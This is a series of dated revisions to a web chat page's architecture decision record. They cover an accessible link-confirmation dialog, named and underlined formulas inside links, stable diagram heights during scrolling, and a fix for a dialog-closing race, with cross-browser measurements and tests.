**What an answer may do is unchanged.** Nothing of a model's is in any of these attributes, whatever its words or a block's language say, and nothing is loosened for them: the cleaning's schema and `harden`'s settings are as they were, and the tests of what an answer can't do pass as they stood. Without the attributes, and with a name that the answer says, `components/chat/markdown.test.tsx` fails.

**An upgrade of `@streamdown/math`** that gives something else than a plugin with its options fails as the module loads, as one of Streamdown that renames a plugin does.

### 2027-01-01: the dialog that shows a link's address is the page's own, and a formula in a link is named

What no longer holds: under "Consequences", that the dialog's look and words are the library's, which those of the buttons on code, tables and diagrams are still; and under "Not done yet", that the dialog doesn't keep the keyboard inside it. Of the revision before this one, that nothing of a model's is in an attribute that the page writes in an answer's words: a formula in a link has one (below). And under "Context" in [ADR 0101](0101-the-pages-words-stay-in-its-code-in-english-until-a-second-language-is-built.md), that the words around a link, "Open external link?", are the library's.

#### Context

Nobody had looked at what a screen reader is told of the page. On 2027-01-01 that was read in the accessibility tree that each engine makes of it, on the end-to-end stack built from `0b514c3`: Chromium 158's over its protocol, Firefox 159's through its accessibility service, and that of Playwright's WebKit, Safari's engine, through its inspector protocol. Two things in an answer were wrong there.

- **The dialog that shows a link's address,** the library's, is a `<div role="button" tabindex="0">` around the three buttons. Safari's engine takes the whole of it for one button, called "Open external link? You're about to visit an external website. https://velora.example/help Copy link Open link", and leaves "Close", "Copy link" and "Open link" out of its tree. Chromium and Firefox have them, as buttons inside a button. It takes no keyboard as it opens, and Tab leaves it for what is behind it. The checker's walk carried it as one of two exceptions ([ADR 0103](0103-an-accessibility-checker-walks-the-pages-places-in-the-end-to-end-tests.md)).
- **A formula in a link's words has no name.** The library draws a link as a button, whose name is made of its words. `[$E = mc^2$](…)` was a button without a name in Chromium and in Firefox, and "E = m c 2" in WebKit; `[the law $E = mc^2$](…)` was "the law" in the first two. With an `aria-label` on KaTeX's `<math>`, set by hand, the two were "E = mc^2" and "the law E = mc^2" in all three.

#### Options considered

**The dialog:**

1. **The library's, as it is,** with its exception in the walk.
    - Con: in Safari's engine nobody who goes by what a screen reader says can press its buttons, and a link is opened by one of them alone.
2. **The library's, put right by a script** that takes the role away once it is on the page.
    - Con: an attribute of the library's that a script changes is back at its next draw; and the keyboard, its place and the order of its stops would be the script's too.
3. **The page's own, which the library asks for** (`linkSafety.renderModal`). Chosen.

**Where the keyboard is as it opens:**

1. **On "Open link",** the first button, where a browser puts it by itself.
    - Con: Enter on a link opens the dialog, and the next Enter, or the repeat of one that is held down, then presses "Open link". Tried on a page of a link and such a dialog: in the three engines a second Enter opened the address, which nobody had seen.
2. **On "Cancel",** as in the questions before a delete.
    - Con: the same second Enter closes the dialog, which was never read.
3. **On the dialog itself.** Chosen: no key but Tab, Escape and those that scroll does anything there, and a screen reader says the dialog's name and its description, which is the address.

#### Decision

**A press on a link brings up a dialog of the page's own** (`LinkDialog` in `components/chat/link-dialog.tsx`), and nothing else of what an answer may do changes: a link opens only after its address was shown, to the same addresses as before, in a new tab that can't reach back.

- **It is a `<dialog>`, opened with `showModal()`:** the browser keeps the keyboard inside it, puts what is behind out of reach and closes it at Escape. It is called by its title, "Open this link?", and described by the address.
- **Its words are the page's:** under the title "This is where it leads:", then the address whole, folded anywhere and never cut, as text and no link, then "Open link", "Copy link" and "Cancel", in this order under Tab. A link may lead to the web or to an email address, and the words say neither.
- **The keyboard is on the dialog as it opens,** put there in the task of the press, before another key is heard. `autofocus` on the dialog, by which HTML has a browser do that by itself, kept it off "Open link" in Firefox and in WebKit, and not in Chromium. And the dialog is scrolled to its beginning then: the browser's own first place for the keyboard, a button at its end, had it scrolled there where it is higher than the window, past the address.
- **"Open link"** opens the address by the library's own function, and closes the dialog. **The second press of two in a row does nothing on it** (a click whose `detail` is above 1; a key's press counts as none): a double click on a link opens the dialog at its first press, and its second lands on whatever is under the pointer by then. In a window of 1280 by 720 px "Open link" stands from 437 to 531 px across and from 389 to 427 down, and an answer's line begins at 416: a link at the beginning of a line in the middle of the window is under it. The review named it; a press on a link and a second one where the button then stood, counted as the second, opened the address in the three engines, as it did with the library's dialog, whose buttons stand there too. **"Cancel", Escape and a press beside the dialog** close it and open nothing. A press that began inside is none beside it, wherever it ends: whoever selects the address draws the pointer out of the dialog.
- **However it was closed, the keyboard is on the link then.** A browser gives it back to what had it at the opening, and in Safari's engine a press of the pointer puts it on no button. So an empty `hidden` element stands beside the link while the dialog is open, and the page puts the keyboard on what is before it. Where the link was folded away meanwhile, the line that opens what it is in has the keyboard, the outermost that is folded: a thought is open while it arrives and folded once its answer begins, and nothing in a folded line takes the keyboard. The review named it, and with a link in a thought the keyboard was on nothing after Escape, in the three engines, opened by the pointer or by Enter.
- **"Copy link" says what came of it,** "Copied.", anew at every press, as a new API key's "Copy" does, and by the same code (`useCopying` in `lib/copying.ts`). Where the clipboard refuses, the address is selected, and the line says so.
- **It stands in the document's body,** outside the answer's `article`, which holds the model's words alone, and outside the log, which would have its words said as the conversation's. Nothing of it is on the page until a link was pressed: the library asks for the dialog beside every link at every draw.
- **A link in a table on the full screen has the dialog over it, and Escape closes the dialog alone.** The library closes such a table by the same key, heard on the document, and lets no key out of the table's own box, in which the link stands, and for React the dialog with it. So nothing of the page's stops the key: a line that did, at the dialog, was taken out in a planted copy and failed no test, and is gone.
- **Where colours are forced,** the dialog, its address and "Open link" each have a line, by classes of the page's own, and the rule in `app/globals.css` for the library's "Open link" is gone ([ADR 0015](0015-the-web-chat-calls-the-api-from-the-browser.md), revision "with forced colours, what stood apart by its ground has a line").

**A formula in a link's words is named by the formula as it was written** (`formulaNames` in `lib/chat/markdown.ts`): an `aria-label` on KaTeX's `<math>`, from the annotation that KaTeX puts beside what it drew, written where a formula that stands alone is made a stop of the keyboard, after `harden`. Beside the digits of a passage's number (the revision of 2026-12-12), it is the one attribute the page writes in an answer's words that holds something a model wrote. React writes it as text, as it writes the same annotation between its tags, and nothing reads an address or a script out of a label. A formula outside a link has none: the engines read its MathML there, and a label would take its place.

**Tests:** of the components, `components/chat/link-dialog.test.tsx`, whose simulated page has two stand-ins for what a dialog of its lacks (`tests/setup.ts`), `components/chat/markdown.test.tsx` and `lib/chat/markdown.test.ts`. End to end, `e2e/link-dialog.spec.ts`: Enter twice and Enter held down on a link open nothing, by what the page asked and by the tabs that came; Tab's order, and that it reaches nothing behind; each way to close it, with the keyboard on the link; a second press, counted as the second, on "Open link"; a link in a thought that was folded under its open dialog; the copy and its refusal; a link in a table on the full screen; and an address of 700 characters in a window of 320 by 480 px. The checker's walk holds the dialog with no exception, and a link that is a formula alone among its answer's markdown.

#### Measured on what was built

Read on the end-to-end stack built from this revision's tree, in the three engines' own trees as under "Context", each state once in each engine (2027-01-01):

- **The dialog** is a dialog called "Open this link?", modal, with a heading, the address in a paragraph of its own, the three buttons and an empty status line, in all three; Chromium and Firefox say it described by the address, and WebKit's protocol has no member for a description. A link to an email address has the same, described by `mailto:help@velora.example`. No `dialog` element is on the page before a press. It stands in the body, in no log and no article, and the answer's article read "Echo: Read the help pages, or write to us." while it was open.
- **Behind it,** nothing of the conversation is in Chromium's tree or in Firefox's, and WebKit says each element of it ignored.
- **The keyboard** is on the dialog as it opens, at a pointer's press and at Enter. After Enter twice in a row on the link the dialog was open, the keyboard on it, and no tab had come. Tab went to "Open link", "Copy link", "Cancel", out of the page, and to "Open link" again, in Chromium and Firefox; Playwright's WebKit on a Mac stops at no button by Tab, here as everywhere on the page. After Escape, after "Cancel" and after a press beside the dialog the keyboard was on its link, in WebKit too.
- **A second press, counted as the second, on "Open link"** opened nothing and left the dialog, and a press of its own then opened the address, in all three.
- **A link in a thought that was folded under its open dialog:** after Escape the keyboard was on the thought's line, "Thought before answering", in all three, opened by the pointer and by Enter.
- **In a window 320 px wide and 640 high,** with an address of 746 characters: the dialog 288 px wide and 602 high, 16 px from the left and 19 from the top, scrolling 256 px down (296 in WebKit) and none sideways, the page none sideways; "Open link" 94 by 38 px, "Copy link" 95 by 38, "Cancel" 79 by 38.
- **A link that is a formula** is a button called "E = mc^2", and one of words and a formula "the law E = mc^2", in all three; a formula beside them, outside a link, has no label.

#### Consequences

- **Easier:** the dialog's words, its look and what it does are the page's to change, and its tests find it by its role and its name.
- **Harder:** an upgrade of Streamdown is checked against how it asks for the dialog: `renderModal`, what it is handed, and that it is asked beside the link's button, which the keyboard goes back to.
- **What it leaves:**
    - **A conversation that leaves the page while the dialog is open takes the dialog with it,** as by the browser's Back, and the keyboard is on nothing then, as it is where it was in the conversation itself.
    - **With the keyboard in a table on the full screen, Escape doesn't close the full screen,** in the three engines: the library hears the key on the document, and its own box around the table lets none out. It closes with the keyboard on nothing, and by "Exit fullscreen". Seen on the way, and the library's, which this revision doesn't change.
    - **Which press of a row one is, the browser says,** and the test says it as its driver has to: a real double click was made in no engine, and what a second tap of a finger is counted as was not seen.
    - **The sentence of a copy that was refused is longer than the line kept for "Copied.",** and the dialog grows by it.
    - **No test holds the dialog while its answer's numbers of passages come,** in a draw of their own, nor under React's StrictMode, which runs its opening twice: it is shown once by the code, which a simulated page can't tell from twice.
    - **A formula in a link's words is said as LaTeX,** `\frac{a}{b}` by its letters, where the engines read a formula between words from its MathML.
    - **Nobody has listened to it.** What an engine has in its tree is what a screen reader is given, and not what it says of it.

#### Why now, and not at the start

The library's dialog came with the library, and did what this record asked of it: it showed the address first. Its role was seen when the page was first held to a checker (ADR 0103), which was told that the page can't write that markup. That it can, and that the buttons are missing from what Safari's engine tells, was read only when the trees were.

### 2027-01-02: a diagram's block keeps its height until it is drawn and is no anchor, and a formula in a link has a line under it

What no longer holds, in the revision "what else the library sizes late: a diagram, and nothing else that was tried": that the text under a diagram jumps up and down as a reader comes up to it, with nothing that puts the reader back.

#### Context

Measured on 2027-01-02, on a production build of `24a25ca` with the fake model, in Playwright's builds of Chromium 158, Firefox 159 and WebKit 27.2, by scripts outside the repository.

- **A diagram's block had four heights.** The library draws a diagram only once its block has been within 300 px of the window for 300 ms, and the element that scrolls cuts off what is outside it, so that it is drawn once it is in view: one that stood 20 px above that element's top edge wasn't drawn in 3 s, in Chromium. Until then the block holds a placeholder and is 292 px high. Then, for one draw, it holds the container of a drawing that is still empty, 172 px, of which a frame is seen in Firefox, and in WebKit now and then; then "Loading diagram…", 144 px; and then the drawing, at its own height, 369 to 420 px for the two measured. A reader who came up to a diagram with the wheel had the text under it jump up by 148 px and down again by 225 to 276, in the three engines.
- **And the browser held on to the block itself.** A browser keeps in its place what is first in the window while something above it changes its height. What is first is the block that crosses the window's top edge, and the top of that one stayed where it was. So the scroller didn't move, and the text did.
- **A formula in a link's words had no line under it.** The library draws a link as a button whose words are underlined, and which otherwise looks like the words around it. What KaTeX draws stands in boxes of its own, under which a browser draws no such line. `[$E = mc^2$](…)` had no line at all, so that nothing said it was a link, and in `[the law $E = mc^2$](…)` the line ended before the formula: in the three engines, light and dark.

#### Options considered

**The line under a formula,** each way tried on the page, with a picture of it in the three engines at twice or three times the size:

1. **An underline for each of the formula's boxes.**
    - Con: it is broken into pieces, and leaves an exponent out.
2. **An underline for every element in it.**
    - Con: it stands under a fraction's numerator too, where it reads as a part of the formula.
3. **A border at the bottom of KaTeX's own element** (`.katex`). Built first.
    - Con: that element ends where a line of its letters does, however far down the formula reaches. The line struck through the denominator of `\dfrac{a}{b}` and crossed the lower limit of a sum: the boxes of their lowest letters ended 11 and 3 to 5 px under it, in the three engines.
4. **A shadow in the border's place,** which takes no room.
    - Con: it looks the same, and is gone where a system's own colours take the place of the page's, which takes shadows away.
5. **A border on the element inside that one which holds what is seen of the formula** (`.katex-html`), made one box, with the border's pixel taken back by a margin. Chosen: one line under the lowest part of the whole formula, the same in the three engines, also with a system's own colours.

#### Decision

Four rules in `app/globals.css`, and two attributes of the page's own, one of which the hook that keeps the reader's place writes. No observer, and nothing that moves the reader: the browser does that.

- **A diagram's block is as high as its placeholder until its drawing is in it.** By what the block holds, an `svg` right inside an element with an image's role, and not by the library's classes of each state. The height is written as the placeholder's own parts, 204 px and 5.5rem, so that it is right with larger letters too: 200 px of its own and four lines of 1 px, and its margins, the block's padding, the row of the block's name and the gap under that, which go by the letters.
- **A diagram that can't be drawn is as high as what it holds.** It has no drawing either. The page marks what it shows in the place of one, `data-as-written` in `components/chat/markdown.tsx`, an attribute with nothing of a model's in it, and the rule leaves that block alone.
- **For a reader who comes up to a diagram, its block is not what the browser holds on to** (`overflow-anchor: none`). The browser takes the first thing after it that is in the window, and keeps that in its place while the block changes its height.
- **For one whom the page has just put in a message, it is, in that message** (`[data-placed]` before it, `overflow-anchor: auto`). A conversation opens where its reader left it ([ADR 0015](0015-the-web-chat-calls-the-api-from-the-browser.md)), which may be in a diagram or right over one, and the diagram is drawn a moment later. Held by the text under it, the reader would be taken from their place by as much as the diagram grows; by its own top, they stay. `useFollow` marks the message on its own element (`components/chat/follow.ts`) as it puts the reader there, and takes the mark off once they do something that scrolls, a turn of the wheel, a finger that moves, a press in the conversation or a key that scrolls, or once the page takes them elsewhere. A scroll that none of those came before leaves it: a browser tells its own move of the scroller the same way, as when it makes up for what grew above the window while a page that was loaded again is still drawn, and the diagram at the place is drawn after that. Not on the element that scrolls, where one mark would do for every message: a rule that asks for an attribute of an element has an engine look through all that is inside it whenever that attribute comes or goes, which there is the whole conversation, and would fall into the reader's first turn of the wheel (below).
- **A formula in a link's words has a line under it,** 1 px, in the colour of its words, under its lowest part: the fifth of the ways above. Nothing else of a link changes, nor the name that a formula in one has.

**What an answer may do is unchanged:** nothing is loosened, and nothing that a model wrote is in the two new attributes.

**Tests:** of the mark, in a page whose sizes the test makes up (`components/chat/follow.test.tsx`): the place's message has it and no other, none has it after a wheel, a key that scrolls, the button to the newest message or another version shown, nor in a conversation that opens at its end, and a scroll that nothing of the reader's came before leaves it. Of the rest, end to end, since only a browser's styles decide it: a conversation left 100 px into a diagram, and one left 8 px over it, each opened again and the diagram drawn anew, with the window's edge at the same pixel of its block in every frame (`e2e/code.spec.ts`); a stored answer with a diagram more than two windows above the window, whose reader comes to where it crosses the window's top edge, no wheel turned, and every frame noted until it is drawn: the block is never lower than it was, and the paragraph under it stays where it stood, to within a pixel; the block's least height, which is its placeholder's with letters of 16 and of 32 px; a diagram that can't be drawn, as high as what it holds (`e2e/code.spec.ts`); and the line under a formula in a link, in the colour of its words and under the ink of a fraction's lowest letter, with none under a formula outside a link, and the same words as high with the link as without (`e2e/answers.spec.ts`).

#### Measured

- **Tried on that build,** the two rules of a diagram put in through a sheet of the probe's own, three rounds an engine, the text under two diagrams watched at every frame as a reader came up with the wheel: each block changed its height once, 292 to 369, 375 or 420 px, and the text under it moved 0 px at each change, in every round, in the three engines. Each engine moved the scroller by what the diagram had grown, 77 to 128 px. With the second rule alone the text stayed as well, over all three or four changes of height; without it, it moved at every change, by as much as the block changed.
- **On what was built,** in Chromium, on the end-to-end stack, a diagram of six steps whose block crossed the window's top edge: 292 px and then 564, the paragraph under it at the same place throughout. With the rule of the height taken out on the page, two frames were 144 px high; with the other one taken out, the paragraph went down by 272.
- **A place at a diagram,** left and come back to in the same page, in the three engines, with diagrams of 369 and 375 px:

    | | Left 100 px into a drawn diagram: where the window's top edge was once it was drawn again | Left 8 px over it |
    |---|---|---|
    | the page as it was before the step (`24a25ca`) | 313 and 319 px into it in Chromium and Firefox, its block having shrunk under the reader on the way; 116 in WebKit | 8 px over it, in all three |
    | the block no anchor, and no message marked, as the step was built first | 193 to 199 px into it | 69 to 75 px into it, the diagram's top gone out of the window |
    | with the mark, as committed | 116 px into it | 8 px over it |

    The 116 px are where the reader is put before the diagram is drawn: 100, and 16 by which a placeholder stands lower in its block than a drawing. Without the mark the browser's move was taken for the reader's own, and the wrong place was kept. With it, the diagram of six steps, whose block goes from 292 to 564 px, was the same: 116 px before and after it was drawn, and 8 px over it before and after.

- **What a mark costs,** by hand, the attribute set and taken away sixteen times, with a rule that asks it of a diagram's block. On the element that scrolls, under 600 messages, where it was not built: 8 ms of style in WebKit (7 to 11), 9 in Chromium, and 45 with the rule written `:where([data-placed] *)`, and 2 in Firefox; an attribute that no rule names, 0. That is where the reader's first turn of the wheel would have it; the wheel itself was not timed. On a message's own element, where it was built: 0 ms (0 to 1) on the largest message of that conversation, of 101 elements; and on an answer of 1,500 lines of code, 16,786 elements, 6 ms in WebKit (5 to 10), 1 in Chromium and 2 in Firefox.
- **The line under a formula,** put in through a sheet of the probe's own, in one paragraph of `[$E = mc^2$](…)`, `[the law $E = mc^2$](…)`, `[$\frac{a}{b} + x_i$](…)`, `[$\dfrac{a}{b}$](…)`, `[$\sum_{i=1}^{n} x_i$](…)` and `[$y_j$ goes on](…)`: one line under the whole of each, under its lowest part, in Chromium, Firefox and WebKit. The paragraph was exactly as high as with no rule at all, 83.9, 83.9 and 83.5 px at a width of 1000 px, and 206.4, 206.1 and 205.2 at 320. Without the margin it was 2 px higher. With a system's own colours, as Chromium emulates them, the line is drawn.

#### What it leaves

- **A diagram's block still changes its height once,** to its own, which nobody knows before it is drawn. With its top in the window and something over it that the browser can hold on to, as for a reader who comes down to it, what is under it moves by that. With its top in the window and nothing over it that the browser can hold, as for a reader who stops right there, the text under it stays, and the diagram's top goes out above by that.
- **An engine that doesn't hold on to anything** while something above the window changes its height has the text move as before. The three that were measured all do.
- **After the page is loaded again, a place at a diagram is far off, as it was.** Left 100 px into a diagram and loaded again, the reader was 230 px into its placeholder in the first frame and 307 to 313 px into the diagram once it was drawn, in the three engines, on the page as it was before the step. On the tree as committed: 246 px and then 323 and 329 in Chromium and WebKit, and in Firefox 146 px over the diagram and then 274. Left 8 px over it: 172 px into the placeholder and 249 to 255 into the diagram, before the step and after it. Until the library's code for diagrams is in, a diagram is a stand-in of another shape, which the place's way doesn't lead through whole; and so far into a placeholder, the browser holds on to what is under it, with the mark or without.
- **A place far down a diagram opens under it.** Left further in than about 276 px, the reader comes back below the placeholder, which is 292 px high: the diagram is above the window then, and isn't drawn until they go up. As before the step. Read in the code, and not tried.
- **Each return to a place in a diagram is 16 px further down it:** the placeholder stands that much lower in its block than a drawing does, and the place is read again from where the reader was put.
- **The mark goes at a press or a key with nothing scrolled.** A press in the conversation, and a Space or an arrow key typed into the box, count as something that scrolls. A reader who comes back to a diagram and begins to write at once has the text under it held, as one who scrolled.
- **A diagram that arrives can have its placeholder's height a second time.** Before its first words make a diagram, it is shown as it was written, lower than a placeholder, and the block is as high as one again for the moment in which the first drawing is made: 160, 292 and 172 px, two frames each of the first two, where it was 160, 144 and 172 before. Seen in Chromium, in one of the four kinds of diagram tried, arriving a word every 110 ms. Over a whole arrival the block changes its height no more often than it did, but for that one: with an answer paced at 12 words a second, in Chromium and WebKit, a flowchart's changed by more than 40 px 6 times, where it was 5 before, a sequence diagram's once, where it was twice, a class diagram's 3 times, where it was 5, and a state diagram's 4 times, as before.
- **A formula that is wider than its line folds as one box.** It begins on a line of its own, and has one line under its last row, as wide as the box, where the words of a link are underlined row by row. The paragraph is 1 to 3 px lower than with no rule then: one of 183.6, 183.2 and 182.0 px was 180.6, 182.1 and 181.0, in Chromium, Firefox and WebKit, in a window 320 px wide.

#### Why now, and not at the start

The run of 2026-12-01 measured the diagram's jump, and the revision of 2026-12-09 wrote it down as a limit and changed nothing. The line was seen to be missing when a formula in a link was given its name, on 2027-01-01. Each is small by itself, and they were taken together with three others that a reader of a conversation meets ([ADR 0015](0015-the-web-chat-calls-the-api-from-the-browser.md), revision "a place is a share of its block in a window of another width, the list's button stays, and the pointer's place is never asked of an element around it").

### 2027-01-02: a link's dialog is gone in the task that closes it

The revision "the dialog that shows a link's address is the page's own, and a formula in a link is named" has the page tell the library that a dialog was closed when the browser says so, at the dialog's `close`, and the library takes the dialog off the page at its next draw. React made that draw in a task of its own, some milliseconds later.

**A press on the link that came in between opened nothing, and neither did any press after it.** The library was told to show a dialog that it took for shown, so nothing was drawn anew; and the dialog, which is shown once, as it comes onto the page, stayed on the page, closed. An Enter held down on a link does that to a person who closes the dialog with Escape, where a repeat of the key falls into those milliseconds. It did so to an end-to-end test, in the fourth run of the whole suite on the tree of the revision above, on a busy machine, the three runs before having passed: `e2e/link-dialog.spec.ts`, "Enter pressed again, or held down, on a link opens no address that nobody has seen", at Escape, then Enter down, and no dialog in 5 s.

**Decision:** the page tells the library inside `flushSync` (`closed` in `components/chat/link-dialog.tsx`): the dialog is off the page before the task that closed it ends, and the next press finds a link whose dialog is not shown. The keyboard is put on the link first, as before.

**Tests:** `components/chat/link-dialog.test.tsx`, "opens again at a press on its link that comes in the very task in which it was closed", which closes the dialog as a browser does and presses the link before anything is drawn. It fails with the mend taken out, at a dialog that isn't there. The end-to-end test is as it was.

**Why now, and not at the start:** the gap is some milliseconds wide, and nothing had pressed into it until a run on a machine that was doing other work.
